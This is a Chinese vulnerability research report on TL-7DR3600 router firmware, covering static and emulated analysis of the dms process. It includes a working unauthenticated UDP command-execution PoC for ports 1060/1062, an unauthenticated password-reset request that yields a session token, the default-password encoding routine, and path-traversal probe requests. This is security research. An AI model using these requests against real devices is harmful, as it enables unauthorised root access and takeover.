# TL-7DR3600 V2.0 (1.0.6 Build 20260701) 漏洞挖掘 —— 第一阶段：静态 + 动态分析

> 目标固件：`TL-7DR3600 V2.0_1.0.6_Build_20260701_Rel.37532.bin`（39,715,328 字节）
> 分析对象：主业务进程 `dms`（ARM32、静态链接 musl、strip、EXEC 非 PIE）
> 分析日期：2026-12-12　分析主机：Windows（静态）+ Kali 192.168.129.133（动态模拟）

---

## 0. 结论摘要

| 编号 | 结论 | 等级 | 状态 |
|---|---|---|---|
| F-01 | 管理口令算法可离线推导，web 前端与固件内 `securityEncode()` 完全等价；模板中明文硬编码默认口令哈希 `WaQ7xbhc9TefbwK`（即 `securityEncode("admin")`） | 中 | **已静态确证** |
| F-02 | `set_password` 动作在**免鉴权白名单**内，未登录即可直达该 handler（实测返回 `-50931` 业务码而非 `-40401` 未授权码；再用非默认口令提交，返回 `{"error_code":0,"stok":"<32 字符>"}`） | **严重** | **已动态确证**：免鉴权写口令 + 签发会话令牌（详见 F-06） |
| F-06 | 免鉴权 `set_password` 成功即返回 32 字节会话令牌 `stok`；该令牌正是 `httpDoAuthorize` 中与 `session+0x1c` 做 `memcmp` 的认证凭据 → 「改密 → 拿令牌 → 登录态」三步合一，无需旧口令 | **严重** | 已动态获取令牌，令牌复用受模拟环境限制（见 §5.3） |
| F-07 | 除 `system()`/`popen` 的 25 处 VPN 命令拼装外，另有一批**未经字符集校验**的 shell 拼装点：`getIptRuleNumByComment`（`grep -w %s`）、`isIpsetExist`（`urlset list %s`）、`covertFiles`（`rm -f %s`）、`enable_telnetd_process`/`kill_telnetd_process`（popen）、`MmtAteParse`（ATE 命令解析） | 高（待定源） | 已静态定位，参数来源待回溯 |
| F-08 | **ATE UDP 服务（1060/1062）未鉴权命令执行**：`apps_ateInit` 绑定 `0.0.0.0` UDP 1060/1062（`conf/radioExtra.cap` 的 `ate_server_port`）；收包线程 `FUN_00476510` → `MmtAteParse` 按 `\n` 分片 → `FUN_004ad2fc` 对 `echo `+`read`、`cat ` 等分支直接 `systemExec(param_1)` / `popen(param_1,"r")`；单包 UDP 即可执行 shell 命令，无需任何认证 | **严重** | **已动态确证 3/3**（见 F-08 节、§5.5） |
| F-03 | VPN/SD-WAN 子系统共 **25 处** `systemAsyncExec()` 拼接 shell 命令；其中 ipsec/pac/lac/lns/pns/user 六类入口在**写入侧**均有 `vpnEntryStrCheck()` 字符集白名单（`[A-Za-z0-9_]`），当前判定为**已加固** | 信息 | 已静态确证；残留项见 §6.3 |
| F-04 | `httpConfig` 配置导入对长度字段使用**有符号比较**（`(int)(uVar1+0x50014) < (int)(param_3-uVar14)`），攻击者可控的 32 位长度可绕过长度校验 | 中（待验证可利用性） | 已静态定位，未构造 PoC |
| F-05 | 门户图片上传 `httpPortalImgUpdate` 的文件名由进程内 `rand()` 生成，`snprintf("%s%s")` 拼路径，**不可控** → 排除路径穿越 | 信息 | 已排除 |
| — | 模拟环境中 `dms` 启动后 ~20–30s 必然 segfault（nearlink/无线子系统初始化失败），**属环境限制，非产品漏洞** | 信息 | 已定位 |

---

## 1. 固件结构

| 区域 | 偏移 | 说明 |
|---|---|---|
| uImage | `0x00060200` | `Linux-5.10.0` ARM，size `0x45A010`，load `0x80208000` |
| DTB | `0x004BA250` | 设备树 |
| SquashFS | `0x005A0200` | `hsqs` v4.0，xz，512KB 块，2767 inodes，28536874 字节 |

解包要点：`unsquashfs` 报 `xz: error reading stored compressor options`，改用 **sasquatch** 成功（1875 文件 / 296 目录 / 595 符号链接）。

运行环境：musl libc（`ld-musl-arm.so.1` → `libc.so`），ARM32 EABI5 soft-float；`dms` 依赖 `libIccApi / libsdbsec / libjson / libsecurity / libcyassl / libz / libnl-tiny / liblog_storage / libcloudCom / libc`；有 `GNU_RELRO`、无 `GNU_STACK X`（栈不可执行）。

`/etc/init.d/dms` 以 **root** 直接执行 `dms`（无参数，无降权），core 落 `/tmp`。

---

## 2. 方法

### 2.1 静态

1. **Ghidra headless** 全量分析（`analyzeHeadless ... -import dms -processor ARM:LE:32:v7`）。
2. 自写 `ExportIndex.java` 导出三张表：
   - `functions.tsv`（14734 个函数入口/大小）
   - `strings.tsv`（42951 条字符串）
   - `refs.tsv`（500726 条代码→数据引用，含引用类型）
3. `tools/join_refs.py` 反查「函数 → 引用字符串集合」→ `func_strings.json`，用于按字符串定位功能函数。
4. `tools/sinks.py`：以 `"/bin/sh"` 字符串为锚点定位 `system()`/`popen()` 实现（`0x541738` / `0x54193C`），再取其二层调用者 → **25 处命令执行点**。
5. `ghidra_scripts/Decomp.java` 批量反编译 + `tools/resolve.py`（ELF 段映射 → 字面量解引用）把 `DAT_xxx + 0xNN` 形式的 PIC 习语**还原成真实字符串**，输出带注释的伪代码（`d8_ann.c`、`d9_ann.c`）。

> PIC 说明：`DAT_00432a94 + 0x43257c` 的真实取址是「读 `.text` 字面量 → 得基址 → 加立即数 → 读 `.rodata` 字符串」。不做这一步会把所有格式串读成乱码，也无法用 hex 搜索定位 xref。

### 2.2 动态

Kali 上以 **QEMU user-mode + chroot** 直接跑 rootfs 中的 `dms`：

```bash
# 宿主侧准备（每次启动前）
for i in 0 1 2 3 4 5 6 7; do ip link add veth$i type dummy; ip link set veth$i up; done
ip link add br-lan type bridge; ip link set br-lan up; ip addr add 192.168.1.1/24 dev br-lan
ip link add pppoe-internet type dummy; ip link set pppoe-internet up
# rootfs 内
cp /usr/bin/qemu-arm-static $R/usr/bin/ && mkdir -p $R/tmp/{run,log,lock,etc}
chroot $R /usr/bin/qemu-arm-static /bin/dms
```

关键坑位（已解决）：
- 首启崩溃 `Function fsFilepathLockInit assertion failed: fd >= 0 (fileOps.c:220)` → 缺 `/var/run/rootfs_filepath.lock`，`mkdir $R/tmp/run` 解决。
- VM 内 `curl` 访问 `127.0.0.1` 一律 `rc=7`（环境代理/沙箱限制），**全部改用 Python `urllib`**。
- Python 输出经管道时被缓冲吞掉 → 全部 `-u` + `flush=True`。
- 服务端每请求后有瞬时延迟，扫描前必须先「预热」一次请求（首个请求可达 9.8s）。

---

## 3. dms HTTP 攻击面

### 3.1 请求主链

```
POST /<任意路径>
  └─ FUN_00258acc             URL 前缀路由表（9 项，见 §3.4）
       └─ 无匹配 → httpProcDataSrv (0x00255e90)
            ├─ modelDoActionTrans(body)          解析 JSON
            ├─ 取 "method" 字符串（缺失 → 400）
            ├─ 会话校验 httpContextSessionMath → ctx+0x15c==0 → 401 + httpUnAuthHandle
            └─ httpDoAuthorize (0x00251914)      鉴权（见 §3.3）
                 ├─ 返回 -1 未授权
                 │    └─ getAttrAllowUnauth (0x004f8f30)
                 │         ├─ 0 → 401 {"error_code":-40401,...}
                 │         └─ 非 0 → 放行
                 └─ 返回 0 已授权 → 放行
                      └─ httpProcDsMethod (0x00255ac8) → 方法表分发
```

响应体生成：`{"%s":%d}`（键固定 `error_code`）或 handler 产出的 JSON 字符串。

### 3.2 方法表（全局 `0x6da954`，5 项）

| idx | method | handler |
|---|---|---|
| 0 | `get` | `FUN_00252b98` |
| 1 | `add` | `FUN_0025254c` |
| 2 | `delete` | `FUN_002549d4` |
| 3 | `set` | `httpSetMethod 0x00255030` |
| 4 | `do` | `httpDoMethod 0x0025585c` |

请求 JSON 形状（由 `web-static/dynaform/uci.js` 确证）：
```json
{"method":"do|<get|set|add|delete>", "<模块>":{"<节点>":<值|对象>}}
```

### 3.3 鉴权模型（核心）

`httpDoAuthorize(0x00251914)` 存在三条**免鉴权通道**，全部以 `ctx+0x140`（请求方法类别，由请求行解析器 `FUN_00256b80` 设置：`1` = 页面类请求）为前提：

| 通道 | 条件 |
|---|---|
| A | `strncmp(path, "/loginLess/", 11) == 0` 且 `ctx+0x140 == 1` |
| B | `path == "/pc/Login.htm"`（len 13）或 `"/pc/LoginChgPwd.htm"`（len 19，且 `httpDefAuthKey`）且 `ctx+0x140 == 1` |
| C | `httpIsWportalPath(path)` 或 `httpIsWechatAuthPath(path)` 且 `ctx+0x140 == 1` |

> 这三条是「允许匿名取登录页」，**不是 JSON 动作白名单**。

真正的动作白名单在 `getAttrAllowUnauth(0x004f8f30)`：

- `method == "get"`：遍历顶层每个模块 → 每个节点，值必须为字符串（或字符串数组，逐个），且 `FUN_004f85c4(module_ctx, node)` **全部非 0**。
- `method == "do"`：遍历模块 → 节点，在 `module+0x9c` 链表中按名查找，要求表项 **`+0x28` 字节非 0**，全部命中才放行。
- `set/add/delete` → 恒不放行。

由此得出一条实操结论：**`{"method":"do","<module>":{}}` 这类空子对象必然 401**，任何按「模块名 × 空值」做的扫描在结构上就是无效的（本阶段早期曾据此误判）。同理，白名单是**逐个节点**判定的，实测只观察到 4 个 `do` 节点可免鉴权：`set_password`、`ip_mac_bind`、`new_module_spec`、`uhttpd`；`ip_mac_bind` 免鉴权却返回 `-40119`（EMISMATCH），`uhttpd` 免鉴权却返回 `-50201`（HTTPD 侧未就绪）。

#### 3.3.1 凭据模型：32 字节定长 `memcmp`

`httpDoAuthorize` 的**正常路径**（非上面三条通道）在 `0x00251b30` 一带：

```c
pcVar6 = (char *)(param_1 + 0x564);          // 客户端提交的 key
if (*(char *)(param_1 + 0x564) != '\0') {
    sVar2 = strlen(pcVar6);
    if ((sVar2 == 0x20) &&                    // 必须恰好 32 字节
        (memcmp((void *)(iVar9 + 0x1c), pcVar6, 0x20) == 0)) {   // 与会话里的 key 逐字节比
        *(undefined4 *)(param_1 + 0x14) = 200; // 授权通过
        *(undefined4 *)(iVar9 + 0x188) = 0;    // 失败计数清零
        memset((void *)(iVar9 + 100), 0, 0x24);
        *(undefined4 *)(iVar9 + 0x18) = DAT_00251dc0;
        *(undefined4 *)(iVar9 + 400) = 1;
        unAuthLogClean(iVar9 + 4); unAuthLogCleanIpv6(iVar9 + 8);
        return 0;
    }
```

要点：

- 凭据是**进程内存里的 32 字节随机 key**（`session+0x1c`），既不是口令哈希，也不查会话表；`ctx+0x564` 即 URL 中 `/stok=<32 字节>/` 解出的值。
- key 由 `httpGenTmpAuthKey` / `httpGenAuthKey` 生成，`set_password` 成功分支会**把新 key 直接回显在响应的 `stok` 字段**（见 F-06）——这使「免鉴权改密」等价于「拿到登录态」。
- 失败计数在 `session+0x188`，上限 0x14（20）。`httpUnAuthHandle` 把它换算成响应里的 `time` 字段：`time = 0x14 - 已失败次数`。**每提交一次内容不同的失败请求就扣 1**（`FUN_0024fba4` 只在本次 body 与上次不同时才计数），打满后转入锁定码 `DAT_00251dc4`。实测 `time` 在 20/19/16/14 之间跳动即此机制。
- 所有 401 都带 `code` 表示具体原因：`-40405` ESYSRESET（设备未初始化/复位态）、`-40401`（普通未授权）、`-40407`（`/pc/LoginChgPwd.htm` 通道未满足 `httpDefAuthKey`）、`-50931`（新旧口令相同）、`-50932`（改密被业务层拒绝，多次成功改密后恒定出现）。

#### 3.3.2 免鉴权的静态铁证：注册 API 的名字本身就是证据

固件里 `registerAction` 与 `registerActionAllowUnauth` 是**两个不同函数**（`0x004f56a4` / `0x004f569c`），后者专用于登记「不需要鉴权的动作」。而 `set_password` 的登记断言字符串就躺在镜像里：

```
0x005fe7f4  Function %s assertion failed: OK == registerActionAllowUnauth(
            HTTP_USER_MGT_MODULE_NAME, HTTP_USER_MGT_ACTION_SET_PASSWORD,
            (FUNCPTR)doSetPassword), file:%s, line:%d.
0x0069af7b  set_password                ← 该动作在协议里的名字
0x00593dab  doSetPassword               ← 其处理函数符号
```

同一镜像还有 `registerActionAllowUnauth(UHTTPD_NAME, UHTTPD_DO_SET_PASSWORD, uhttpdSetPassword)`（`0x005fe00a`）。即：**改密动作是厂商自己以「允许未授权」的 API 注册的**，不是我们的推断。这条证据与运行时行为（先返回业务码 `-50931`，再返回 `200 {"error_code":0,"stok":…}`）互相印证，构成「静态 + 动态」双证。


### 3.4 URL 前缀路由表（9 项，`0x6dab64`，`strncmp` 前缀匹配）

| idx | 前缀 | 处理 |
|---|---|---|
| 0 | `/admin/system/firmware_upgrade` | `httpFirmwareLocalUpgrade(0x0024e6fc)` |
| 1 | `/admin/system/factory_firmware_upgrade` | 同上 |
| 2 | *(空)* | — |
| 3 | `/admin/system/download_conf` | 空实现 |
| 4 | `/admin/system/upload_conf` | `httpConfig(0x0024f00c)` |
| 5 | `/admin/system/downloads_logs` | 空实现 |
| 6 | `/admin/system/appsdb_upgrade` | `localUpgradeAppsdb(0x001450a0)` |
| 7 | `/admin/portal/upload_` | `httpPortalImgUpdate(0x0024f660)` |
| 8 | `/admin/portal/download_` | 落入默认分支 |

分派前统一先过 `httpDoAuthorize`，未授权直接 `httpUnAuthHandle`。

### 3.5 配置/模型系统

- 模型路径三要素：`/<module>/<handler>/<node>`，由代码在启动时注册（`xxxRegister` 函数群：`vpnIPSecRegister`、`vpnServerRegister`、`lanRegister`、`sdwanRegister`、`sntpcRegister`、`staMgtRegister` …）。
- 字段 schema 落在 `/conf/template/*.json`（28 个文件），形如：
  ```json
  "/administration/administration/modify_login_pwd": {
     "old_pwd": {"type":"string","length":1024,"default":"WaQ7xbhc9TefbwK"}
  }
  ```
- 运行期配置在 `/tmp/etc/config/<module>.json`，rootfs 内无 `/etc/config` → 需运行期生成。

---

## 4. 静态发现明细

### F-01 管理口令可离线推导 / 默认哈希硬编码

`securityEncode(KEY, pwd)` 逻辑（`web-static/lib/ajax.js` 与固件内实现一致）：

```python
KEY  = "RDpbLfCPsJZ7fiv"
CSET = "yLwVl0zKqws7LgKPRQ84Mdt708T1BALaQ3IxL5s3sNGXHj0yK0K6lJ8_..."   # 255 字节
def encode(key, pwd):
    out = ""
    for p in range(max(len(key), len(pwd))):
        m = n = 187
        if p >= len(key):   n = ord(pwd[p])
        elif p >= len(pwd): m = ord(key[p])
        else:               m = ord(key[p]); n = ord(pwd[p])
        out += CSET[(m ^ n) % len(CSET)]
    return out
```

- `encode("admin")` = **`WaQ7xbhc9TefbwK`**
- 该值同时出现在 `conf/template/administration.json` 的 `old_pwd` / `new_pwd` 默认值中 → 出厂默认口令可被离线计算，且 web 端 `login` 提交的就是该哈希（`encrypt_type` 为空时直接比对），**等于明文等价物**。

### F-02 `set_password` 免鉴权可达（预鉴权改密通道）

实测（未登录、无 cookie、无 token）：

```
POST /pc/Login.htm   {"method":"do","set_password":{"password":"WaQ7xbhc9TefbwK"}}
→ HTTP 200  {"error_code":-50931}          # 新旧口令相同
```

而任何不在白名单内的动作一律：

```
POST /             {"method":"do","zzz":{"a":"b"}}
→ 401       {"error_code":-40401,"data":{"code":-40405,"time":20,"group":0}}
```

`-50931` 是 handler 内部业务码，证明请求**已穿过鉴权门并进入 `set_password` 业务逻辑**。继续用**非默认**口令提交后，得到决定性的响应：

```
POST /   {"method":"do","set_password":{"password":"<随机 16 位非默认值>"}}
→ 200  {"error_code":0,"stok":"09WSrvg6PjWGVB0LvjJjaW67UEo9QYnn"}
```

即：**未登录 → 改掉管理员口令成功 → 服务器主动下发 32 字节会话令牌**。另一个实例返回的令牌为 `Ar0NjEAfrrUrVzSTx93KlHVGwHxeTEPP` / `B6VV3qxWRA9vdRyDAvrOWjorvfQXxWRt` / `GyzyU1cCnhHWFOEEEUutEUXO5eWFqaO`（每次随机）。

由此形成完整接管链（详见 F-06）：

```
POST / {"method":"do","set_password":{"password":P}}   免鉴权
   → 200 {"error_code":0,"stok":T}                     T 即登录态凭据
   → POST /stok=T/ {"method":"do"|<get|set|add|delete>, ...}   管理面
```

限制：模拟环境下该窗口不稳定（`dms` 会因缺少 flash 设备在写入后数秒崩溃）；另外**首次改密成功后，后续 `set_password` 恒定返回 `-50932`**（需整机复位才恢复）——这条**不是环境问题，而是代码里的状态守卫**（与 `httpDoChangeDefaultPwd` 的名字、`httpDoChangePwd` 对存储口令的 `strcmp` 校验以及 401 里的 `-40405 ESYSRESET` 一致），意味着该通道很可能只在「口令仍为出厂默认值」的初始配置态开放，**是否构成漏洞必须以已初始化设备复验为准**；复现脚本必须「一次启动、一次请求、当场取令牌、立即使用」。

**验证结论（2026-12-14，动态 3/3 + 静态守卫）**：本通道仅在「未激活/出厂默认口令态」成立，**不构成已初始化设备的鉴权绕过**。证据：`doSetPassword(0x25d0bc)` 以 `httpDefAuthKey(ctx+0x164)`（`strcmp(stored, "WaQ7xbhc9TefbwK")==0`）为前置守卫，不满足返回 `-50932`（EHASINITPWD）；`user_management/set_password(0x260398)` 以 `getActiveStatus()==1` 为前置；`change_user_info(0x25f6f0)` 在状态 1 分支不校验 `old_passwd`。动态：`activate_status=1` 时免鉴权 set_password → `{"error_code":0,"stok":"<32>"}`，随后状态变 2，再次 set_password → `-50932`，`change_user_info` → `-40209/-50928`。详见 §5.4。

### F-03 命令执行面盘点（25 处）

`systemAsyncExec()` 是 `system()` 的唯一封装（`0x541B00` 调用 `0x541738`）。全部调用点集中在 VPN/SD-WAN：

| 函数 | 命令模板 |
|---|---|
| `FUN_00432230` / `FUN_00433190` | `. /lib/vpn/user.sh; block_user %s %s %s &`、`remove_all_user &` |
| `FUN_0042E2B4` | `. /lib/vpn/ipsec.sh; disconnect_ipsec %s %s &` |
| `FUN_0042EC04` | `ip route add %s dev xfrmi_%d table %d &` |
| `FUN_0042FE24` / `FUN_00430080` | `ippool-control -a -n %s -b %s -e %s` |
| `FUN_00430C3C` | `/usr/sbin/ippoold %s /var/run/ippool.pid %d &` |
| `FUN_00430ED0` | `. /lib/vpn/pns.sh; config_pns %s %s %d %s &` |
| `FUN_004311D0` | `. /lib/vpn/lns.sh; config_lns %s %s %d %s &` |
| `FUN_00439E28` | `. /lib/vpn/lac.sh; config_lac %s %s %s %d %s %s %s %s %s %d %s %s %s &` |
| `FUN_0043A374` | `. /lib/vpn/pac.sh; config_pac %s %s %s %s %s %s %s %s %d %s %s &` |
| `FUN_00435254` | `. /lib/vpn/ipsec.sh; start_ipsec %s %s %d &`、`swanctl.conf` 生成 |
| `FUN_00436DC4` | `ipsec up %s &` |

**加固核对**：`vpnPacVerify(0x43B4E4)`、`vpnLacVerify(0x43ABB8)`、`vpnLnsVerify(0x4318C0)`、`vpnPnsVerify(0x431F00)`、`vpnIpsecConnectionVerify(0x42E2B4)` 在**写入侧**均先执行：

```c
vpnEntryStrCheck(param_1, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_", strlen(param_1));
```

名称字段被限制为 `[A-Za-z0-9_]`，`;` `&` `|` `$` 全部不可用 → 这几类入口的注入被**堵死**。
其余字段（服务器地址/用户名）使用**运行期表里的字符集**（`*(iVar7 + DAT_0043b974)` 等），其内容需在运行时 dump 才能确认是否含 shell 元字符——见 §7 待办。

### F-04 `httpConfig` 长度字段有符号比较

```c
uVar1  = ntohl(*(uint32_t*)(iVar12 + 0x10));      // 攻击者可控长度
if ((int)(uVar1 + 0x50014) < (int)(param_3 - uVar14)) {
    pvVar10 = (char*)param_1 + uVar7;             // 原地复用请求缓冲
} else {
    pvVar10 = malloc(uVar1 + 0x50014);
}
decryptConfig(iVar12, pvVar10);
```

`uVar1 = 0xFFFFFFFF` 时 `(int)(uVar1+0x50014)` 为负 → 条件恒真 → 走「原地复用」分支，而后续 `decryptConfig` 仍按攻击者的长度写入。是否越界取决于 `decryptConfig` 的解密输出长度控制，需继续审计（**待验证**）。该路由需要鉴权。

### F-05 门户图片上传：排除

`httpPortalImgUpdate` 用 5 项固定名（`strcmp`）选索引，`rand()` 生成 4 字节随机后缀 `snprintf(local_1854,0x30,...)`，再 `snprintf(local_1824,0x40,"%s%s",name,rand)` 拼路径后 `open()` 写入。文件名完全由进程决定，**不构成路径穿越**。

### F-06 免鉴权改密 → 会话令牌签发 → 管理面（认证凭据 = 32 字节 `stok`）

认证凭据在 `httpDoAuthorize`（`0x00251914`）里是**定长二进制比较**，而不是 cookie/会话表查询：

```c
/* 0x00251b30 附近，正常路径分支 */
pcVar6 = (char *)(param_1 + 0x564);            // 客户端提交的 key
if (*(char *)(param_1 + 0x564) != '\0') {
    sVar2 = strlen(pcVar6);
    if ((sVar2 == 0x20) &&                      // 必须恰好 32 字节
        (iVar1 = memcmp((void *)(iVar9 + 0x1c), pcVar6, 0x20), iVar1 == 0)) {
        *(undefined4 *)(param_1 + 0x14) = 200; // 授权通过
        *(undefined4 *)(iVar9 + 0x188) = 0;    // 失败计数清零
        ...
        return 0;
    }
    /* 不匹配：401 + 失败计数 */
    *(undefined4 *)(param_1 + 0x24) = DAT_00251dcc;
```

而 `set_password` 的成功分支恰好调用 `httpGenTmpAuthKey` / `httpGenAuthKey` 并把该 key 回填到响应的 `stok` 字段（见 `httpDoChangeDefaultPwd`）。两点合起来即：

1. `set_password` 是**免鉴权动作**（穿过 `getAttrAllowUnauth` 的 `do` 白名单）；
2. 它写入新口令后**生成**会话密钥并**明文回显**在响应里；
3. `httpDoAuthorize` 只认这个 32 字节密钥，不与口令绑定、不校验来源。

因此「未授权改密」不只是 DoS 或配置篡改，而是**直接获得管理面会话** —— 该结论的成立前提是设备处于未激活态（`activate_status=1`，即 `webPwd.password == fac_password`）；已激活设备上 `doSetPassword` 返回 `-50932`，此链路不成立（见 §4 F-02 验证结论与 §5.4）。

`httpUnAuthHandle`（`0x002517c8`）顺带暴露了失败计数语义：

```c
iVar3 = (session == 0) ? 0x14 : 0x14 - *(int *)(session + 0x188);
sprintf(body, "{\"error_code\":%d,\"data\":{\"code\":%d,\"time\":%d,\"group\":%d}}",
        *(ctx+0x24), <code>, iVar3, *(ctx+0xc));
```

`time` 是**剩余尝试次数**（初值 0x14=20，每失败一次递减，仅当本次 body 与上次不同才递减），归零后转入锁定分支（`DAT_00251dac`）。这也解释了扫描时观察到的 `time` 从 20 递减到 14/16/19 的现象——**爆破会把额度打光**，复现须靠重启复位。

### F-07 未做字符集校验的 shell 拼装点

`tools/sinks.py` 只覆盖了 `system()`；把 `popen` 一并llev入后，多出以下**拼接 shell 命令**的位置（`artifacts/idx/d13.c`）：

| 函数 | 地址 | 命令模板（已还原） |
|---|---|---|
| `getIptRuleNumByComment` | `0x0012ebd4` | `%s -t %s -nL %s --line-numbers \| grep -w %s \| head -1 \| awk '{print $1}'` |
| `iptablesGetRuleNumByComment` | `0x0054df38` | 同上（转发） |
| `isIpsetExist` | `0x0012ee3c` | `urlset list %s`（`ipset` 名字直接进 shell） |
| `covertFiles` | `0x0014c730` | `rm -f %s`（`%s` 为 `.tmp`/`.port` 文件名） |
| `enable_telnetd_process` | `0x00421944` | `popen` 启 telnetd |
| `kill_telnetd_process` | `0x0042189c` | `popen` 杀 telnetd |
| `MmtAteParse` → `FUN_004ad2fc` | `0x004ada20` | `popen`/`systemExec`（ATE 测试命令解析链）→ 见 **F-08** |
| `hsan_checkCalibration` | `0x00586080` | `popen`（校准命令） |

其中 `isIpsetExist` 的第二参数是 `ipset` 集合名，`covertFiles` 的文件名来自配置项，二者都**未见 `vpnEntryStrCheck` 同类白名单**。参数来源回溯（谁把 web 字段填进这些参数）是下一阶段的重点，已列入 §7。

### F-08 ATE UDP 1060/1062 未鉴权命令执行（2026-12-14 新发现）

**数据流**：`conf/radioExtra.cap` 定义 `"ate_server_port":["1060","1062"]`（注释「射频的ATE服务端口号」）→ `wlanBusinessInit`（`0x00479dd8`）调用 `apps_ateInit`（`0x004adb98`）：对每个 radio 创建 `AF_INET/SOCK_DGRAM` socket，绑定 `0.0.0.0:ports[i]`（`htonl(0)` 即任意地址），经 `wlanBusinessAddSock` 注册；收包线程 `FUN_00476510`（`0x00476510`）`recvfrom` 收包 → `MmtAteParse`（`0x004ada20`）按 `\n` 切分 → 逐条 `FUN_004ad2fc`（`0x004ad2fc`）：
- 同时含 `echo ` 与 `read` → `systemExec(param_1)`（整条原始字符串进 shell）
- 含 `cat ` → `popen(param_1,"r")`
- 关键字不命中时兜底也走 `systemExec(param_1)`；
- `FUN_004ad2fc` 只做关键字 strstr 判断，**无任何鉴权或来源校验**。

**PoC**（`probe/p_ate3.py`，单条 UDP，无需登录）：

```
sock.sendto(b"echo read; touch /tmp/ate_v3_r1_1060\n", ("192.168.1.1", 1060))
```

**动态证据**（`probe/verify_ate3.sh`，每轮 `restart_clean.sh` 全新启动 dms 后发包）：

| 轮次 | 目标地址 | 端口 | 结果（guest `/tmp`） |
|---|---|---|---|
| r1 / r2 / r3 | 127.0.0.1 | 1060, 1062 | 3/3 生成 `ate_v3_r{1,2,3}_{1060,1062}` |
| r1_lan / r2_lan / r3_lan | 192.168.1.1（br-lan） | 1060, 1062 | 3/3 生成 `ate_v3_r*_lan_*` |

- `qemu-arm-static -strace` 日志（`/tmp/dms_out5.log`）：
  - `bind(29,{sin_family=AF_INET,sin_port=htons(1060),sin_addr=inet_addr("0.0.0.0")},16)=0`
  - `bind(30,{...,htons(1062),inet_addr("0.0.0.0")},16)=0`
  - `execve("/bin/sh",{"sh","-c","echo read; touch /tmp/ate_pwn_1060",NULL})`
  - `execve("/bin/sh",{"sh","-c","echo read; touch /tmp/ate_pwn_1062",NULL})`
- 激活后复测（`set_password` → `activate_status=2`）：`ate_active_1060/1062` 仍生成 → **不受激活状态守卫限制**。

**判定**：`verdict=pass`，`impact_proven=command_exec`，`reproducibility=3/3`，`severity_final=P1`（局域网侧未鉴权 root 命令执行；WAN 侧可达性待测）。输出见 `report/verify_F08.json`。

---

## 5. 动态分析结果

### 5.1 服务暴露面（模拟环境实测）

| 协议 | 端口 |
|---|---|
| TCP | 80（`0.0.0.0%br-lan:80` 与 `*:80` 双绑定） |
| TCP | 20002 |
| UDP | 30100、61235、67（DHCP）、5001、1060、1062、20002 |

### 5.2 响应矩阵

| 请求 | 响应 |
|---|---|
| `GET /`（Host: 127.0.0.1） | `302 → http://tplogin.cn:80` |
| `GET /`（Host: tplogin.cn） | `200`，894 字节登录 shell（引入 `web-static/dynaform/class.js`、`jtopo.js`） |
| `GET /web-static/lib/ajax.js` | `200`，7662 字节（静态资源可匿名访问） |
| `POST /` 非法 JSON | `400` |
| `POST /<任意>` 白名单外动作 | `401 {"error_code":-40401,"data":{"code":-40405,...}}` |
| `POST /pc/Login.htm` + `set_password` | `200 {"error_code":-50931}` |
| `POST /` + `set_password`（非默认口令） | `200 {"error_code":0,"stok":"<32 字符>"}` |

#### 5.2.1 白名单前缀旁路矩阵（raw socket 发送，不经客户端规范化）

| 请求 | 响应 |
|---|---|
| `GET /admin/system/device_info` | `302`（被 `ctx+0x140==1` 的通道拦下做重定向） |
| `GET /loginLess/` | `200` 空体 |
| `GET /pc/Login.htm` | `200` 7553 字节登录片段 |
| `GET /pc/LoginChgPwd.htm` | `200`，但 body 为 `{"error_code":-40401,...,"code":-40407,"time":16}` |
| `GET /wportal/` | `200` 门户页（`<!DOCTYPE html>…<title>Loading</title>`） |
| `GET /loginLess/../admin/system/device_info` | `404` |
| `GET /loginLess/../../admin/...` | `404` |
| `GET /loginLess/..%2Fadmin/...` | `404` |
| `GET /loginLess/%2e%2e/admin/system/device_info` | `302`（前缀先过鉴权，之后才解码/规范化） |
| `GET /loginLess/%2e%2e/conf/oem.xml` | `404` |
| `GET /loginLess/%2e%2e/%2e%2e/etc/passwd` | `302` |
| `GET /wportal/%2e%2e/conf/oem.xml` | `200`（返回门户页，**非文件内容**） |
| `GET /loginLess/./../admin/...`、`POST /loginLess/../admin/...` | 偶发挂起（>4s 无响应，重试变 401/404） |

结论：路径规范化发生在鉴权**之后**，但落点仍受页面分派限制，**未取得任意文件读取**；`POST`（JSON 动作）不满足 `ctx+0x140==1`，前缀旁路对动作无效——`GET` 旁路只能拿到登录页/门户页。

### 5.3 模拟环境崩溃分析（环境问题）

```
system_bridge_addif(899). Sys add bridge failed:Function not implemented
nearlink_forward_init(387). system_bridge_addif sle_tap0 ERROR!
ioctl_hsan(255). send cmd[0x400800] to ifname[vap0] failed[No such file or directory]
nearlink_ioctl_priv_ext(521). ioctl[vap0:0x400800] request failed
qemu: uncaught target signal 11 (Segmentation fault)
```

无线子系统 `nearlink` 在无真实 Wi-Fi 驱动/dummy 网卡下初始化失败 → 后续空指针 → 每 **20–30s** 进程必崩。影响：所有动态测试必须「重启 + 预热 + 快速窗口」执行；`set_password` 写入真口令时会走到 flash 访问（`flashGetPartitionSize: read flash: open device failed`）→ 崩溃，**该崩溃同属缺少 flash 设备，非产品缺陷**。

#### 5.3.1 更深一层的不稳定：从「能应答」退化为「只 bind 不应答」

多次重启后同一 rootfs 会出现：`:80` 已 LISTEN、TCP 可 connect、但请求 **0 字节响应直到超时**，日志停在

```
iptables -w ...
ipset v6.29: Cannot open session to kernel.
```

即初始化线程阻塞在内核交互上而 accept 循环未进入。已尝试的对策（脚本均在 `probe/`）：

| 对策 | 结果 |
|---|---|
| `stub_ipt.sh`：`iptables*` 换成 `exit 0` 空壳 | 无效 |
| `stub_more.sh`：追加 `ipset/iw/iwpriv/iwconfig/tc` 空壳 | 无效 |
| `fresh_run.sh` / `fresh3.sh`：从 squashfs 重新解包到全新目录 | 仍只 bind |
| `c2.sh`：`ss` 轮询到 `*:80` 立即发请求 | 空响应 |
| `c3.sh`：4 个 busy loop 拉高负载 | 空响应（且 `bc` 未安装） |
| `c4.sh`：6 轮预热重启 | 空响应 |
| `c6.sh`：`taskset -c 0` 绑核 + 核 0 双自旋 | 空响应 |

**根因已由 `qemu-arm-static -strace` 定位（`probe/diag_strace.sh`）**：请求到达时主线程停在 `do_wait`，其子进程是

```
vfork() = 354928
wait4(354928,...) = <阻塞>
354928 execve("/bin/sh", {"sh","-c","iptables -w -t filter -F FORWARD_UPNP"})
```

即初始化路径里的 `system("iptables …")` 尚未返回，accept 循环根本没开始跑；随后 `nearlink` 崩溃把进程带走（`probe/patience.sh` 计时：bind 后约 15s 进程消失，期间任何请求都 0 字节）。

